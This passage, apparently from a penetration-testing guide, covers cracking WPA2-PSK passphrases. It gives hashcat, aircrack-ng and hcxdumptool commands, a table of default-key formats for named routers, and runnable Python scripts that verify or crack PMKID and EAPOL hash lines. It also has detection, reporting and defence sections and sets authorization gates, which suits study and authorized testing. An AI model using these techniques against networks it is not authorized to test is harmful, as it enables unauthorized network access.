PBKDF2 + PTK + MIC chain. Operational discipline matters more
than exotic attacks: most real recoveries come from a sensible
candidate order and clean session management.

### Baseline commands

    # benchmark the actual host on the actual mode first
    hashcat --benchmark -m 22000

    # straight wordlist
    hashcat -m 22000 lab.22000 rockyou.txt

    # wordlist + the shipped best-practice rule set
    hashcat -m 22000 lab.22000 rockyou.txt -r rules/best64.rule

    # large distilled rule set (external, see below)
    hashcat -m 22000 lab.22000 rockyou.txt \
        -r rules/OneRuleToRuleThemAll.rule

    # hybrid: wordlist with a 4-digit suffix space appended
    hashcat -m 22000 -a 6 lab.22000 words.txt ?d?d?d?d

    # combinator: two lists joined (vendor default patterns)
    hashcat -m 22000 -a 1 lab.22000 adjectives.txt nouns.txt

    # pure mask with length increment
    hashcat -m 22000 -a 3 lab.22000 '?d?d?d?d?d?d?d?d' \
        --increment --increment-min=8 --increment-max=10

Rule sets, named precisely: `best64.rule` ships inside
hashcat's own `rules/` directory and is the sane default first
pass. `OneRuleToRuleThemAll.rule`, published by NotSoSecure, is
a single large rule file distilled from the most productive
rules across public rule sets; it multiplies a wordlist by
tens of thousands of mutations per word, so run it after the
cheap passes, on the best list, with deduplication handled by
hashcat's rule engine accounting in the progress display.
hashcat also ships the much larger `dive.rule` for long
engagements. Rule count is not coverage: report which sets ran.

### Sessions, potfile, and result handling

    # named session for a long run; survives interruption
    hashcat -m 22000 lab.22000 biglist.txt \
        -r rules/best64.rule --session=lab-site-a -w 3

    # resume exactly where it stopped
    hashcat --restore --session=lab-site-a

    # show what has been recovered so far, and what remains
    hashcat -m 22000 lab.22000 --show
    hashcat -m 22000 lab.22000 --left

- Recovered results accumulate in the potfile
  (`~/.local/share/hashcat/hashcat.potfile` by default; pin it
  per engagement with `--potfile-path`). The potfile contains
  plaintext passphrases: it is credential evidence and inherits
  the storage rules from the Authorization section.
- `-O` enables optimized kernels with candidate-length limits;
  WPA2 candidates are 8-63 characters, so confirm the limit
  does not silently truncate long passphrases before using it.
- `--status` with the progress display gives candidates tested,
  current rate, and ETA per attack. Log those numbers; the
  report's cost claims come from them, not from the benchmark.
- Multiple 22000 lines with different SSIDs multiply the cost
  of every candidate by the number of distinct salts. Lines
  sharing an SSID share the PBKDF2 work. Structure runs
  accordingly: one SSID's lines per run where budgets matter.

### Mask attacks against ISP-router default keyspaces
A mask attack is only rational when the default key format for
the specific router model and firmware generation is evidenced
- from the label photograph in the survey, the vendor's own
documentation, or published default-key research for that
model. Documented pattern families include:

| Vendor / family | Documented default pattern | Keyspace | Combinatorics at 1,000,000 H/s |
|---|---|---|---|
| TP-Link (many models) | 8 decimal digits | 10^8 = 100,000,000 | ~2 minutes full space |
| Numeric 10-digit labels (several ISPs) | 10 decimal digits | 10^10 | ~2.8 hours full space |
| BT Home Hub (several generations) | 10 chars from a restricted hex-like alphabet | up to 16^10 = 2^40 | ~12.7 days full space |
| Virgin Media Hub (documented write-ups) | 8 lowercase letters from a 23-letter set excluding i, l, o | 23^8 ~= 7.8 x 10^10 | ~21.7 hours full space |
| NETGEAR (many models) | adjective + noun + 3 digits, e.g. pattern of "fluffyunicorn123" | list-dependent, ~10^8-10^9 | minutes-hours with combinator + hybrid |
| Thomson / SpeedTouch (legacy) | key derived from serial via SHA-1 (public "stkeys" research) | collapses to serial space once model is known | algorithm recovery, not brute force |
| UPC (legacy, "upc_keys" research) | passphrase derived from device serial | collapses to serial space | algorithm recovery, not brute force |

Working method for the table's numbers: full-space time =
keyspace / rate; expected time to hit is half the full space on
average. Rates must be the measured rate of the engagement's
own hardware from `--benchmark -m 22000` and the run logs, not
the 1 MH/s illustration. The vendor-algorithm rows are the
important lesson: for several widely deployed families the
default key is a deterministic function of the serial number or
MAC, so the correct "attack" is implementing the published
derivation and generating the small candidate set, not renting
more GPUs. Verify the pattern against the exact model and
firmware in the survey before spending either kind of effort -
vendors change generators between hardware revisions, and a
mask built on the wrong generation burns the whole budget
proving nothing.

### What not to do
- Do not run unfiltered lists containing sub-8-character
  candidates; they cannot be WPA2 passphrases and they inflate
  the reported candidate count.
- Do not present an exhausted rockyou run as a strength
  measurement. State the budget exactly as Phase 7 requires.
- Do not crack the same SSID's lines on two hosts with the
  same candidate space; split by attack or by keyspace range
  (`--skip`/`--limit` exist for exactly this) and merge via
  `--show` on a shared potfile copy.

## Deep dive: aircrack-ng as an independent verification cracker
A second, independent implementation is the cheapest defence
against a pipeline bug producing a false negative (or a false
positive). aircrack-ng cracks on CPU directly from the capture:

    aircrack-ng -w rockyou.txt -b 00:14:6C:7E:40:80 lab-cap.cap

- `-b` pins the target BSSID; without it aircrack-ng stops at
  an interactive network-selection prompt when several BSSIDs
  are present.
- aircrack-ng consumes the original .cap, not the 22000 file,
  so agreement between aircrack-ng and hashcat cross-validates
  the conversion step as well as the candidate.
- Expect thousands to low tens of thousands of keys per second
  per core - orders of magnitude below a GPU hashcat run. Its
  role is verification of a recovered passphrase and small
  bespoke lists (label candidates, site words), not bulk work.
- airolib-ng precomputes PMKs for a fixed ESSID into a database
  so repeat runs skip the PBKDF2 cost. It is worth building
  only when the same SSID is attacked repeatedly with large
  lists; for a one-off engagement it costs more than it saves.
- The aircrack-ng suite ships a known-value test capture
  (test/wpa.cap: SSID "Harkonen", BSSID 00:14:6C:7E:40:80,
  passphrase "12345678"). Cracking that file with a list
  containing the known passphrase is the fastest end-to-end
  sanity check of a fresh aircrack-ng install.

## Protocol attacks in context: KRACK and FragAttacks
These are not passphrase attacks and do not replace any phase
of the workflow. They belong in the operator's model because
clients ask about them, and because their mechanisms explain
several defences recommended later.

### KRACK - key reinstallation (Vanhoef, 2017)
The 4-way handshake's cryptography was never broken. Its state
machine was. If message 3 is retransmitted - which the standard
permits, because message 4 can be lost - a vulnerable supplicant
reinstalls the already-installed PTK. Reinstallation resets the
CCMP packet number (the data-confidentiality nonce) to zero and
resets the replay counter. Consequences follow from nonce reuse
under a repeated key:

- CCMP: the keystream for nonce 0 is reused, so recorded frames
  can be decrypted by XOR against known-plaintext frames, and
  captured frames can be replayed because the replay counter
  was reset.
- TKIP: the same, plus the Michael MIC key can be recovered,
  enabling frame forgery in one direction.
- GCMP: nonce reuse leaks the GHASH authentication key,
  enabling forgery in both directions - the catastrophic case.

The worst implementation variant was in wpa_supplicant 2.4-2.6
(Linux, and therefore most Android devices of the era): the
retransmitted message 3 was accepted in a form that caused an
all-zero temporal key to be installed, reducing decryption to
a known key. The fix, deployed by patches in 2017 and folded
into later standard maintenance, is conceptually simple: a key,
once installed, is never reinstalled, and nonce/replay state is
never reset by a retransmission.

What remains relevant to a WPA2-PSK assessment today:

- Unpatched embedded and IoT clients still ship in estates;
  KRACK exposure is a client-fleet finding, not a PSK finding,
  and is tested (if in scope at all) with the research scripts
  from the KRACK publication site against lab clients, never
  improvised against production devices.
- KRACK is the standing proof that "the crypto is sound" and
  "the protocol is safe" are different claims; reports should
  not blur them.

### FragAttacks - fragmentation and aggregation flaws (Vanhoef, 2021)
A survey-level summary suffices here. FragAttacks collected
flaws in 802.11 frame fragmentation and aggregation, several
of them design flaws present since the features were
introduced and therefore affecting WPA2 and WPA3 alike:

- The A-MSDU aggregate-frame flag was not authenticated, so
  under specific conditions a client could be tricked into
  processing attacker-supplied content as aggregated frames.
- Fragments of different keys or different frames could be
  mixed: the fragment cache did not require all fragments of
  a frame to arrive under the same key or in one protected
  context (the CVE-2020-24586/24587/24588 design set, plus a
  series of implementation CVEs in specific drivers).
- Practical impact demonstrated by the research: injecting
  plaintext frames toward a client and exfiltrating selected
  fragments, under preconditions that include attacker
  proximity and, for several variants, victim interaction or
  specific network features.

Mitigations are firmware and driver updates; fragmentation is
rarely used on modern networks, which limits exposure.
FragAttacks is orthogonal to passphrase strength: it does not
recover the PSK and a strong PSK does not close it. Record it
in reports as a patch-level observation about the client and
AP fleet, not as part of the PSK finding.

## Deep dive: offline verification of a recovered PSK
A passphrase reported by hashcat is verified three ways, in
increasing order of intrusiveness: recompute the PMK and check
it against a published vector (pipeline sanity), recompute the
MIC or PMKID from the candidate independently of hashcat
(result proof), and - only if association is in scope - a
single controlled association (operational proof). The script
below performs the first two. It is complete and runnable.

```python
#!/usr/bin/env python3
"""Verify a candidate WPA2 passphrase against .22000 hash lines.

Usage:
    python3 verify_psk.py <hash.22000> <candidate>
    python3 verify_psk.py --selftest

Supports WPA*01 (PMKID) lines and WPA*02 (EAPOL) lines with
Key Descriptor Version 1 (HMAC-MD5) or 2 (HMAC-SHA1-128).
Version 3 (AES-CMAC) lines are reported as unsupported.
"""
import hashlib
import hmac
import sys


def pmk(passphrase: bytes, ssid: bytes) -> bytes:
    """PBKDF2-HMAC-SHA1, 4096 iterations, 256-bit PMK."""
    return hashlib.pbkdf2_hmac("sha1", passphrase, ssid, 4096, 32)


def prf(key: bytes, label: bytes, data: bytes, nbytes: int) -> bytes:
    """IEEE 802.11 PRF: HMAC-SHA1(key, label || 0x00 || data || i)."""
    out = b""
    counter = 0
    while len(out) < nbytes:
        out += hmac.new(key, label + b"\x00" + data + bytes([counter]),
                        hashlib.sha1).digest()
        counter += 1
    return out[:nbytes]


def derive_ptk(pmk_: bytes, aa: bytes, spa: bytes,
               anonce: bytes, snonce: bytes) -> bytes:
    """PRF-384 PTK for CCMP. For TKIP request 64 bytes instead."""
    data = (min(aa, spa) + max(aa, spa)
            + min(anonce, snonce) + max(anonce, snonce))
    return prf(pmk_, b"Pairwise key expansion", data, 48)


def check_pmkid(fields, passphrase: bytes) -> bool:
    pmkid_want = bytes.fromhex(fields[2])
    aa = bytes.fromhex(fields[3])
    spa = bytes.fromhex(fields[4])
    ssid = bytes.fromhex(fields[5])
    p = pmk(passphrase, ssid)
    got = hmac.new(p, b"PMK Name" + aa + spa,
                   hashlib.sha1).digest()[:16]
    return hmac.compare_digest(got, pmkid_want)


def check_eapol(fields, passphrase: bytes) -> bool:
    mic_want = bytes.fromhex(fields[2])
    aa = bytes.fromhex(fields[3])
    spa = bytes.fromhex(fields[4])
    ssid = bytes.fromhex(fields[5])
    anonce = bytes.fromhex(fields[6])
    eapol = bytearray(bytes.fromhex(fields[7]))
    # Key Information is bytes 5-6 of the EAPOL-Key frame; its low
    # three bits are the Key Descriptor Version.
    keyver = int.from_bytes(eapol[5:7], "big") & 0x07
    # EAPOL-Key frame layout: the key nonce field starts at
    # byte 17 (4-byte 802.1X header + 13 fixed bytes) and the
    # MIC field occupies bytes 81..96. In message 2 the nonce
    # field carries the SNonce.
    snonce = bytes(eapol[17:49])
    eapol[81:97] = b"\x00" * 16  # MIC is computed with itself zeroed
    kck = derive_ptk(pmk(passphrase, ssid), aa, spa,
                     anonce, snonce)[:16]
    if keyver == 1:
        mic = hmac.new(kck, bytes(eapol), hashlib.md5).digest()
    elif keyver == 2:
        mic = hmac.new(kck, bytes(eapol), hashlib.sha1).digest()[:16]
    else:
        raise ValueError("descriptor version 3 (AES-CMAC) unsupported")
    return hmac.compare_digest(mic, mic_want)


def main() -> int:
    if sys.argv[1] == "--selftest":
        # Published IEEE 802.11i PMK test vector.
        got = pmk(b"password", b"IEEE").hex()
        want = ("f42c6fc52df0ebef9ebb4b90b38a5f90"
                "2e83fe1b135a70e23aed762e9710a12e")
        assert got == want, got
        print("selftest OK: PMK vector reproduced")
        return 0
    path, candidate = sys.argv[1], sys.argv[2].encode()
    hits = 0
    with open(path, encoding="ascii") as fh:
        for line in fh:
            line = line.strip()
            if not line.startswith("WPA*"):
                continue
            fields = line.split("*")
            try:
                ok = (check_pmkid(fields, candidate)
                      if fields[1] == "01"
                      else check_eapol(fields, candidate))
            except ValueError as exc:
                print(f"skipped: {exc}")
                continue
            print(("MATCH   " if ok else "no match"), line[:60], "...")
            hits += ok
    return 0 if hits else 1


if __name__ == "__main__":
    raise SystemExit(main())
```

How the proof chain is used in an engagement:

1. `--selftest` first, on the machine that will be quoted in
   the report. If the published PMK vector does not reproduce,
   nothing downstream is trustworthy.
2. Run the script against the target 22000 file with the
   recovered candidate. A MATCH from code that shares no
   implementation with hashcat closes the "tool said so" gap.
3. Cross-check with hashcat itself: `hashcat -m 22000
   lab.22000 --show` must list the same passphrase from the
   potfile.
4. Reconnect proof, only where association is authorized: one
   association with a supplicant configuration naming the lab
   SSID and the recovered passphrase, recorded with timestamps:

       network={
           ssid="MUSE-LAB-24"
           psk="the recovered passphrase goes in the vault copy only"
       }

   Success is a completed 4-way handshake and a DHCP lease or
   the scope-agreed reachability check - then disconnect. The
   plaintext passphrase in any working config file is evidence
   and is destroyed with the working captures.

## Assessing passphrase strength for the report
A recovered (or surviving) passphrase is reported as a cost
figure, not an adjective. The methodology:

### Keyspace math
For a passphrase drawn uniformly from an alphabet of size A at
length L, the keyspace is A^L and the entropy is L x log2(A)
bits. Expected offline time is keyspace / (2 x rate); worst
case is keyspace / rate. Reference points, all at an
illustrative 1,000,000 candidates/second:

| Passphrase form | Keyspace | Entropy | Expected crack time |
|---|---|---|---|
| 8 digits | 10^8 | 26.6 bits | ~50 seconds |
| 8 lowercase letters | 26^8 ~= 2.1 x 10^11 | 37.6 bits | ~1.2 days |
| Human word + 4 digits (rule space) | list-dependent, ~10^9-10^11 | ~30-37 bits effective | hours to weeks |
| 12 chars, mixed 62-symbol alphabet, random | 62^12 ~= 3.2 x 10^21 | 71.4 bits | ~50 million years |
| 5-word generated passphrase (7776-word list) | 7776^5 ~= 2.8 x 10^19 | 64.6 bits | ~450,000 years |
| 16 chars, lowercase + digits, random | 36^16 ~= 8.0 x 10^24 | 82.7 bits | ~10^11 years |

Human-chosen passphrases do not get their nominal row. They
fall into the pattern families listed in the Techniques
section, and rule-based attacks search those families first;
the honest report figure for a human passphrase is the budget
that actually recovered it (candidates tested, rule set, time)
or the budget that failed to.

### Default-PSK vendor algorithms as a research pattern
Before assuming any label default is random, check whether
the vendor generation is covered by published default-key
research. The recurring shapes, each verified against the
specific model in the survey before use:

- Derivation from serial number: the Thomson/SpeedTouch
  "stkeys" research showed default keys equal to the first 10
  hex characters of a SHA-1 digest over a serial-derived
  string; the UPC research showed a comparable serial-to-key
  derivation. Where a derivation is public, the keyspace is
  the serial space, and the finding is "default key is
  computable from information printed on the device and often
  derivable from the SSID/MAC", which is critical regardless
  of how random the key looks.
- Patterned generation: adjective+noun+digits (NETGEAR-style)
  and restricted-alphabet labels (the Virgin Media and BT
  rows in the cracking section) are searched as patterns, not
  brute-forced blindly.
- Never-changed installation defaults: the label key survives
  because setup wizards do not force a change. The remediation
  is process (change on install, record in a vault), not a
  longer label.

### Reporting language
State: pattern family, keyspace or candidate budget, measured
rate on named hardware, expected vs observed time, and what
the same budget buys against the recommended replacement
(generated passphrase per the Defence notes). Never convert
"not recovered" into an entropy claim.

## Detection, defence, and protocol context
### What defenders can see
- Deauthentication bursts are the loudest artefact of this
  entire skill: dozens of reason-7 frames from one transmitter
  in under a second, followed by a reconnection handshake. Any
  WIDS baseline flags it; the engagement should assume the
  frames are in the client's logs with exact timestamps.
- PMKID solicitation is quieter: an association attempt from
  an unknown station MAC that does not proceed to traffic. It
  is visible in AP association logs but rarely alerted on.
- Passive capture is undetectable in principle. Defence
  planning that assumes capture attempts will be noticed is
  planning to be wrong; the defence is a passphrase whose
  offline cost is prohibitive, not detection of collection.

### PMF / 802.11w, precisely scoped
Protected Management Frames (IEEE 802.11w) integrity-protect
deauthentication and disassociation frames after key
establishment: unicast robust management frames are protected
with the session keys and broadcast ones with a separate
integrity group key (IGTK) using BIP (AES-CMAC). Effects on
this skill's techniques:

- Forged deauth no longer works against PMF-required clients;
  deauth-assisted capture is effectively closed.
- Passive handshake capture is unchanged - EAPOL frames are
  not management frames and PMF does not hide them.
- PMKID solicitation is unchanged; the exchange happens at
  association time, before management-frame protection applies.
- PMF therefore raises capture friction and kills the noisy
  attack, but contributes nothing to passphrase strength.
  Reports must not credit PMF as a cracking defence.

### Adjacent surfaces, deliberately one line each
- WPS has its own attack surface and recovery attacks; see
  the dedicated WPS skill - here it is only recorded as
  enabled or disabled in the survey.
- WPA3-SAE replaces the PSK exchange with a password-
  authenticated key exchange that resists offline dictionary
  attack; see the dedicated WPA3 skill - here it matters only
  that a transition-mode network still exposes the WPA2 leg
  assessed by this skill.

### When to recommend leaving PSK behind
Recommend Enterprise (802.1X/EAP) or WPA3 migration, rather
than a better PSK, when any of these hold: staff or device
churn makes shared-secret rotation operationally impossible;
per-user revocation or per-user accountability is a stated
requirement (audit, compliance, incident response); the same
SSID serves more than a small, stable group; or a recovered
passphrase in this assessment reached resources whose owners
assumed identity-level control. PSK cannot express "which
person connected", and no passphrase length fixes that.

### Strong-PSK policy math
Where PSK stays, size the secret against the attacker's
budget, not against a complexity rule. An attacker sustaining
2,000,000 candidates/second for one full year tests about
6.3 x 10^13 candidates (about 2^46). A generated passphrase
with at least 70 bits of entropy (for example 6 words from a
7776-word list, about 77.5 bits, or 13+ random characters from
a 62-symbol alphabet) puts the expected crack time beyond
10^5 years at that rate and keeps it impractical even if
hardware improves a hundredfold during the secret's life.
Anything human-invented should be assumed to live in the
30-40 bit effective range until testing proves otherwise -
which is the entire reason this skill exists.

## Evidence & reporting
Use the chain Evidence -> Finding -> Path for every claim.
A claim without its evidence item is an opinion and is labelled
as such or removed.

### Evidence items to collect

| ID pattern | Item | Contents |
|---|---|---|
| EV-CAP-nn | Raw capture | Hashed pcap/pcapng, channel, BSSID, time window |
| EV-HASH-nn | Converted hash set | 22000 lines, conversion summary, tool version |
| EV-CRK-nn | Cracking log | Strategy, candidates tested, rate, duration, outcome |
| EV-SUR-nn | Survey record | AP/client table, ciphers, PMF, WPS, signal, photos if allowed |
| EV-AUTH-nn | Authorization record | Signed scope extract covering each active step taken |

### Finding structure
Each finding states:

- Title: the weakness in one line (for example "Recoverable
  WPA2 passphrase shared across three sites").
- Evidence: the EV IDs that prove it, with the redacted
  passphrase form (length, character classes, pattern family)
  rather than the secret itself in the report body.
- Path: how an attacker reaches the result: proximity needed,
  capture method available to them, offline cost observed on
  recorded hardware, and what network access recovery grants.
- Impact: broadcast-domain access, traffic decryption for
  captured sessions, lateral reach actually authorized and
  demonstrated (or explicitly not demonstrated).
- Remediation: rotation scope, generation method, uniqueness,
  and the migration option appropriate to the estate size.

### Reporting negatives honestly
- "Not recovered" must carry the budget: candidates, strategies,
  hours, and hardware rate. A passphrase that survives a bespoke
  list may fall to a larger corpus; the report says what was
  tried, not that recovery is impossible.
- Distinguish "no PMKID exposed" from "PMKID not tested" and
  "no handshake captured" from "network not crackable". Absence
  of capture is an engagement limitation, not a security property.
- If deauthentication was not authorized, state that capture
  relied on natural reconnections and that an unrestricted
  attacker would not share that limitation.

## Defence notes
Defensive guidance is part of the deliverable. Present it as
measured options with trade-offs, not as a generic checklist.

- Passphrase generation: use a generated passphrase of at least
  16 characters (or 5+ word generated passphrase) from a reputable
  generator. Human-invented "complex" passphrases cluster in
  predictable families that rule-based cracking exploits.
- Uniqueness: one passphrase per site and per purpose. Guest,
  staff, IoT, and operational networks must not share a secret.
- Rotation triggers: staff departure, contractor exposure,
  suspected disclosure, device loss, and any recovery in an
  assessment. Calendar-only rotation of a strong generated
  secret adds little; event-driven rotation matters.
- Distribution: never print the staff passphrase in public areas,
  never reuse the label default, and deliver guest access via
  a separate SSID/VLAN or a captive system with expiry.
- Segmentation: assume the PSK will eventually leak. Place
  wireless clients on a segment whose access to servers, OT,
  and management interfaces is filtered as if it were untrusted.
- PMF: require Protected Management Frames (802.11w) where the
  client fleet supports it. PMF does not strengthen the PSK but
  removes trivial deauthentication and raises capture friction.
- Disable WPS entirely, including PIN and push-button modes left
  enabled by default. Disable TKIP and WPA1 transition modes.
- PMKID exposure: prefer AP firmware/configuration that does not
  emit PMKID unless fast roaming genuinely requires it, and keep
  firmware current; the decision is a trade-off to document.
- Migration path: estates needing per-user revocation, individual
  accountability, or certificate authentication should plan for
  WPA2/WPA3-Enterprise (802.1X) or WPA3-SAE with a strong secret
  and PMF required, rather than stretching PSK beyond its model.
- Monitoring: alert on deauthentication floods, rogue APs with
  the corporate SSID, and repeated association failures. Wireless
  intrusion detection is noisy but the baselines are site-specific
  and learnable.

## Common mistakes
- Capturing with channel hopping enabled and presenting a partial
  handshake as evidence the network resisted cracking.
- Cracking an unvalidated conversion: zeroed nonces, missing
  beacons, or replay mismatches guarantee failure regardless of
  passphrase weakness.
- Reporting "not cracked" without candidates, time, and hardware,
  implying a strength the test never measured.
- Deauthenticating every client on the BSSID repeatedly when one
  targeted, authorized burst was the agreed maximum.
- Confusing SSIDs: cracking a neighbour's handshake because the
  SSID string matched while the BSSID was never confirmed.
- Mixing handshakes from different SSIDs into one cracking run
  and forgetting the SSID is the PBKDF2 salt.
- Using wordlists containing sub-8-character candidates for WPA2
  and counting them as coverage.
- Storing the recovered passphrase in the report, a ticket, or a
  chat message instead of the designated credential evidence store.
- Joining the network after recovery and exploring without a
  separate post-access authorization.
- Treating PMKID absence as a configuration win without noting
  that ordinary handshake capture remains fully available.

## Worked walkthrough

End-to-end on a tester-owned lab AP (SSID `MUSE-LAB-24`, passphrase
chosen by you, no other clients), then the same oracle chain proven
offline with synthetic material so the pipeline can be validated on
any machine, radio or not. Nothing here touches a network you do
not own.

> [!CAUTION]
> **Authorization gate.** Record the lab AP's SSID, BSSID, channel,
> and the permitted modes (passive, PMKID request, association)
> before transmitting anything. On a real engagement those values
> come from the scope record; the lab values below never transfer.

### Step 1 — Capture from your own AP and convert

With the lab AP powered and in range, and NetworkManager /
wpa_supplicant stopped so they cannot fight the adapter for the
interface (hcxdumptool puts the adapter into monitor mode itself;
do not pre-set monitor mode with another tool):

```bash
sudo systemctl stop NetworkManager.service wpa_supplicant.service
sudo hcxdumptool -i wlan0 -w lab-cap.pcapng --rds=1
# Ctrl-C once the status display shows a PMKID or an EAPOL pair
# for the lab BSSID, then restore normal networking:
sudo systemctl start wpa_supplicant.service NetworkManager.service

hcxpcapngtool -o lab.22000 -E lab-essids.txt lab-cap.pcapng
sha256sum lab-cap.pcapng lab.22000
grep -i "$(printf 'MUSE-LAB-24' | xxd -p -c 256)" lab.22000
```

Read the full `hcxpcapngtool` summary, not just the hash count:
confirm the ESSID bytes decode to exactly `MUSE-LAB-24`, the BSSID
is the lab AP's, and no replay-mismatch or zeroed-nonce warnings
attach to the lines you keep. If the AP returns no PMKID, that is
the documented absence case from the PMKID deep dive — reconnect
the lab client and take the passive handshake instead; do not
escalate to deauthentication unless the scope record allows it.

### Step 2 — Prove the oracle offline, no radio required

Save as `wpa_lab.py` and run `python3 wpa_lab.py`. It builds a
PMKID line and an EAPOL message-2 line from invented lab values in
the real mode-22000 layout, writes `lab.22000` and `lab-words.txt`,
and cracks both lines against a five-candidate wordlist using only
the standard library. This is the known-value pipeline check from
Phase 6: if this does not recover the lab passphrase, no negative
result on a real capture means anything.

```python
#!/usr/bin/env python3
"""Offline WPA2-PSK lab: build PMKID + EAPOL oracles, crack both.

Everything is synthetic and tester-owned: SSID, MACs, nonces and the
passphrase are invented here. No radio is touched. The two hash lines
written to lab.22000 use the real hashcat mode-22000 field layout, so
the same file can be fed to `hashcat -m 22000` where hashcat exists.
"""
import hashlib
import hmac
import struct

SSID = b"MUSE-LAB-24"
AP = bytes.fromhex("00146c7e4080")
STA = bytes.fromhex("000fb53a9c21")
ANONCE = bytes(range(32))
SNONCE = bytes(range(32, 64))
PASSPHRASE = b"correct-horse-42"          # the lab AP's own PSK
WORDLIST = [b"password123", b"letmein-2024", b"correct-horse-42",
            b"Tr0ub4dor&3", b"muse-lab-24"]


def pmk(passphrase, ssid):
    return hashlib.pbkdf2_hmac("sha1", passphrase, ssid, 4096, 32)


def prf(key, label, data, nbytes):
    out, counter = b"", 0
    while len(out) < nbytes:
        out += hmac.new(key, label + b"\x00" + data + bytes([counter]),
                        hashlib.sha1).digest()
        counter += 1
    return out[:nbytes]


def kck(passphrase):
    data = (min(AP, STA) + max(AP, STA)
            + min(ANONCE, SNONCE) + max(ANONCE, SNONCE))
    ptk = prf(pmk(passphrase, SSID), b"Pairwise key expansion", data, 48)
    return ptk[:16]


def build_eapol_m2(passphrase):
    """A message-2 EAPOL-Key frame carrying a valid MIC (keyver 2)."""
    rsn_ie = bytes.fromhex(
        "30140100000fac040100000fac040100000fac020000")
    frame = bytearray(99 + len(rsn_ie))
    frame[0] = 2                                   # 802.1X version
    frame[1] = 3                                   # type: Key
    struct.pack_into(">H", frame, 2, len(frame) - 4)
    frame[4] = 2                                   # descriptor: RSN
    struct.pack_into(">H", frame, 5, 0x010A)       # key info, ver 2 + MIC
    struct.pack_into(">H", frame, 7, 16)           # key length
    struct.pack_into(">Q", frame, 9, 1)            # replay counter
    frame[17:49] = SNONCE
    struct.pack_into(">H", frame, 97, len(rsn_ie))  # key data length
    frame[99:] = rsn_ie
    mic = hmac.new(kck(passphrase), bytes(frame), hashlib.sha1).digest()[:16]
    frame[81:97] = mic
    return bytes(frame), mic


def pmkid(passphrase):
    return hmac.new(pmk(passphrase, SSID), b"PMK Name" + AP + STA,
                    hashlib.sha1).digest()[:16]


def hash_lines():
    essid = SSID.hex()
    eapol, mic = build_eapol_m2(PASSPHRASE)
    zeroed = bytearray(eapol)
    zeroed[81:97] = b"\x00" * 16                   # MIC stored zeroed
    return [
        f"WPA*01*{pmkid(PASSPHRASE).hex()}*{AP.hex()}*{STA.hex()}"
        f"*{essid}***01",
        f"WPA*02*{mic.hex()}*{AP.hex()}*{STA.hex()}*{essid}"
        f"*{ANONCE.hex()}*{bytes(zeroed).hex()}*00",
    ]


def check(line, candidate):
    f = line.split("*")
    if f[1] == "01":
        return hmac.compare_digest(pmkid(candidate), bytes.fromhex(f[2]))
    frame = bytearray(bytes.fromhex(f[7]))
    frame[81:97] = b"\x00" * 16
    mic = hmac.new(kck(candidate), bytes(frame), hashlib.sha1).digest()[:16]
    return hmac.compare_digest(mic, bytes.fromhex(f[2]))


def main():
    # Published IEEE 802.11i PMK vector guards the derivation itself.
    assert pmk(b"password", b"IEEE").hex() == (
        "f42c6fc52df0ebef9ebb4b90b38a5f90"
        "2e83fe1b135a70e23aed762e9710a12e")
    lines = hash_lines()
    with open("lab.22000", "w", encoding="ascii") as fh:
        fh.write("\n".join(lines) + "\n")
    with open("lab-words.txt", "wb") as fh:
        fh.write(b"\n".join(WORDLIST) + b"\n")
    for line in lines:
        hits = [w for w in WORDLIST if check(line, w)]
        print(f"WPA*{line.split('*')[1]} oracle -> "
              f"{[h.decode() for h in hits]}")
        assert hits == [PASSPHRASE], hits
    print("PROVEN: PMKID and EAPOL oracles both recover the lab PSK")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

Expected output, exactly:

```text
WPA*01 oracle -> ['correct-horse-42']
WPA*02 oracle -> ['correct-horse-42']
PROVEN: PMKID and EAPOL oracles both recover the lab PSK
```

Where hashcat is installed, the generated file is the same input
the real capture produces, so the GPU path is exercised unchanged:

```bash
hashcat -m 22000 lab.22000 lab-words.txt --potfile-path lab.potfile
hashcat -m 22000 lab.22000 --potfile-path lab.potfile --show
```

### Step 3 — Interpret, report, clean up

| Observation | Meaning | Next action |
|---|---|---|
| PMKID line present, passphrase recovered | Clientless oracle; anyone in range gets the same line | Report recovery cost (candidates, rate, time); rotate to a generated passphrase |
| Only EAPOL line, passphrase recovered | Handshake oracle; needs a connecting client, still passive | Same report; note capture trigger and dwell time |
| Lines present, wordlist exhausted | Not recovered within that budget — never "secure" | State candidates/strategies/time exactly; widen only within scope |
| No PMKID, no handshake | Capture problem or quiet network, not resistance | Recapture passively; check channel lock and BSSID filter |

Verify any recovered passphrase independently (the verification
script in this skill, or one authorized association), store it
only in the credential evidence location, and delete working
captures, `lab.22000`, and the potfile per the retention agreement.
Retest after rotation: the old passphrase must fail against a fresh
capture, and the new generated passphrase must survive the same
wordlist and rule budget that recovered the old one.

## Self-check
Before closing the engagement, confirm each item in writing:

- [ ] Authorization recorded SSID, BSSID, location, modes, and
      time window before any active frame was sent.
- [ ] Every active step taken (PMKID request, deauth, association)
      appears in the log with time, target, and authorizing clause.
- [ ] Target identity was confirmed by BSSID, not SSID alone.
- [ ] Capture files were hashed at creation and worked on as copies.
- [ ] Conversion output was read in full and warnings resolved.
- [ ] A known-value test hash was cracked on the same pipeline.
- [ ] Cracking report states candidates, strategies, rate, and time
      for both positive and negative outcomes.
- [ ] Recovered passphrase, if any, was verified, stored only in
      the credential evidence location, and redacted in the report.
- [ ] No out-of-scope network was deauthenticated, associated with,
      or retained in evidence beyond incidental survey notes.
- [ ] Findings follow Evidence -> Finding -> Path with EV IDs.
- [ ] Defence notes address generation, uniqueness, segmentation,
      PMF, WPS, and a realistic migration path.
- [ ] Working captures and secrets were deleted or retained exactly
      as the retention agreement specifies, and deletion is logged.

## Sources & references
- IEEE Std 802.11i-2004 (and its roll-up into IEEE Std
  802.11-2020), clause on RSNA key hierarchy: PMK/PTK
  derivation, the PRF construction, KCK/KEK/TK split, EAPOL-Key
  MIC, and the PMKID definition ("PMK Name" || AA || SPA).
  IEEE Std 802.11w-2009 for Protected Management Frames and
  BIP. PMK test vector as reproduced in the hostap /
  wpa_supplicant source tree test material.
- Moriarty, K., Kaliski, B., Rusch, A., "PKCS #5: Password-
  Based Cryptography Specification Version 2.1", RFC 8018
  (PBKDF2 definition). http://www.rfc-editor.org/info/rfc8018 Housley, R., "Using Advanced Encryption
  Standard (AES) Key Wrap with Padding", and the AES Key Wrap
  specification, RFC 3394 (message 3 Key Data encryption).
- Steube, J. (hashcat team), "New attack on WPA/WPA2 using
  PMKID", hashcat forum announcement and hashcat.net write-up,
  August 2018 - the original PMKID attack publication,
  including the HMAC-SHA1-128 derivation and the clientless
  collection property. https://hashcat.net/forum/thread-7717.html
- hashcat documentation and wiki: mode 22000
